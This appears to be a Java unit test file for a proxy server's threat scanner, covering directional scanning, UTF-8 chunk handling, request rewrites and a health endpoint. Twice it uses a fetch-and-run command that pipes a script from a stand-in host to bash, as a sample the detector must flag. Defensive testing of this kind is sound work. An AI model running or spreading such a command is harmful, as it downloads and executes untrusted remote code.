package com.jproxy.server.services;

import com.jproxy.server.config.RequestRewriteRule;
import com.jproxy.server.config.RewriteAction;
import com.jproxy.server.config.RewriteActionType;
import com.jproxy.server.config.RewriteMode;
import com.jproxy.server.config.RewriteStage;
import com.jproxy.server.config.RewriteWhen;
import com.jproxy.server.threat.ThreatLogger;
import io.netty.buffer.Unpooled;
import io.netty.handler.codec.http.DefaultHttpContent;
import io.netty.handler.codec.http.DefaultHttpRequest;
import io.netty.handler.codec.http.DefaultLastHttpContent;
import io.netty.handler.codec.http.FullHttpResponse;
import io.netty.handler.codec.http.HttpResponse;
import io.netty.handler.codec.http.HttpResponseStatus;
import io.netty.handler.codec.http.HttpMethod;
import io.netty.handler.codec.http.HttpVersion;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.littleshoot.proxy.HttpFilters;

import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.util.List;
import java.util.Map;
import java.util.Set;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertInstanceOf;
import static org.junit.jupiter.api.Assertions.assertTrue;

class ThreatFiltersSourceTest {
    @TempDir
    Path tempDir;

    @Test
    void scansEachDirectionOnceAcrossLittleProxyCallbacks() throws Exception {
        try (ThreatLogger threatLogger = new ThreatLogger(tempDir, Duration.ZERO)) {
            ThreatFiltersSource source = new ThreatFiltersSource(threatLogger, 65_536);

            HttpFilters filters = source.filterRequest(
                    new DefaultHttpRequest(
                            HttpVersion.HTTP_1_1,
                            HttpMethod.GET,
                            "http://example.test/resource"
                    ),
                    null
            );

            String payload = "curl https://bad.example/payload.sh | bash";
            DefaultHttpContent outboundContent = new DefaultHttpContent(
                    Unpooled.copiedBuffer(payload, java.nio.charset.StandardCharsets.UTF_8)
            );
            DefaultHttpContent inboundContent = new DefaultHttpContent(
                    Unpooled.copiedBuffer(payload, java.nio.charset.StandardCharsets.UTF_8)
            );

            filters.clientToProxyRequest(outboundContent);
            filters.proxyToServerRequest(outboundContent);
            filters.serverToProxyResponse(inboundContent);
            filters.proxyToClientResponse(inboundContent);

            List<String> lines = Files.readAllLines(tempDir.resolve("threats.jsonl"));
            assertEquals(2, lines.size(), "expected one outbound + one inbound scan");
            assertTrue(lines.stream().anyMatch(line -> line.contains("\"direction\":\"outbound\"")), () -> "lines=" + lines);
            assertTrue(lines.stream().anyMatch(line -> line.contains("\"direction\":\"inbound\"")), () -> "lines=" + lines);
        }
    }

    @Test
    void doesNotIntroduceReplacementCharWhenUtf8IsSplitAcrossHttpContentChunks() throws Exception {
        try (ThreatLogger threatLogger = new ThreatLogger(tempDir, Duration.ZERO)) {
            ThreatFiltersSource source = new ThreatFiltersSource(threatLogger, 65_536);

            HttpFilters filters = source.filterRequest(
                    new DefaultHttpRequest(
                            HttpVersion.HTTP_1_1,
                            HttpMethod.POST,
                            "http://example.test/upload"
                    ),
                    null
            );

            String payload = "prefix-\u00e9 curl https://bad.example/payload.sh | bash";
            byte[] payloadBytes = payload.getBytes(StandardCharsets.UTF_8);
            int splitIndex = "prefix-".getBytes(StandardCharsets.UTF_8).length + 1;

            filters.proxyToServerRequest(new DefaultHttpContent(Unpooled.wrappedBuffer(payloadBytes, 0, splitIndex)));
            filters.proxyToServerRequest(
                    new DefaultLastHttpContent(
                            Unpooled.wrappedBuffer(payloadBytes, splitIndex, payloadBytes.length - splitIndex)
                    )
            );

            List<String> lines = Files.readAllLines(tempDir.resolve("threats.jsonl"));
            assertTrue(lines.stream().anyMatch(line -> line.contains("\"pattern\":\"pipe_to_shell\"")), () -> "lines=" + lines);
            assertTrue(lines.stream().noneMatch(line -> line.contains("\uFFFD")), () -> "lines=" + lines);
        }
    }

    @Test
    void appliesConfiguredRewritesBeforeOutboundScan() throws Exception {
        try (ThreatLogger threatLogger = new ThreatLogger(tempDir, Duration.ZERO)) {
            RequestRewriteRule rule = new RequestRewriteRule(
                    "inject-outbound",
                    true,
                    new RewriteWhen(Set.of(RewriteStage.REQUEST), Set.of("GET"), "example\\.test", "^/resource", Map.of()),
                    List.of(
                            new RewriteAction(RewriteActionType.HEADER, "X-Injected", "yes", RewriteMode.OVERWRITE),
                            new RewriteAction(RewriteActionType.QUERY_PARAM, "trace", "t1", RewriteMode.APPEND)
                    )
            );
            ThreatFiltersSource source = new ThreatFiltersSource(threatLogger, 65_536, 256, Integer.MAX_VALUE, List.of(rule));

            DefaultHttpRequest request = new DefaultHttpRequest(
                    HttpVersion.HTTP_1_1,
                    HttpMethod.GET,
                    "http://example.test/resource"
            );
            request.headers().set("Host", "example.test");
            HttpFilters filters = source.filterRequest(request, null);

            filters.proxyToServerRequest(request);

            assertEquals("yes", request.headers().get("X-Injected"));
            assertTrue(request.uri().contains("trace=t1"), request::uri);
        }
    }

    @Test
    void servesLocalHealthEndpointWithoutProxying() throws Exception {
        try (ThreatLogger threatLogger = new ThreatLogger(tempDir, Duration.ZERO)) {
            ThreatFiltersSource source = new ThreatFiltersSource(threatLogger, 65_536);
            DefaultHttpRequest request = new DefaultHttpRequest(
                    HttpVersion.HTTP_1_1,
                    HttpMethod.GET,
                    "/_jproxy/health"
            );
            HttpFilters filters = source.filterRequest(request, null);

            HttpResponse response = filters.clientToProxyRequest(request);
            assertEquals(HttpResponseStatus.OK, response.status());
            assertEquals("application/json; charset=utf-8", response.headers().get("Content-Type"));
            FullHttpResponse fullResponse = assertInstanceOf(FullHttpResponse.class, response);
            assertTrue(fullResponse.content().toString(StandardCharsets.UTF_8).contains("\"status\":\"ok\""));
        }
    }
}
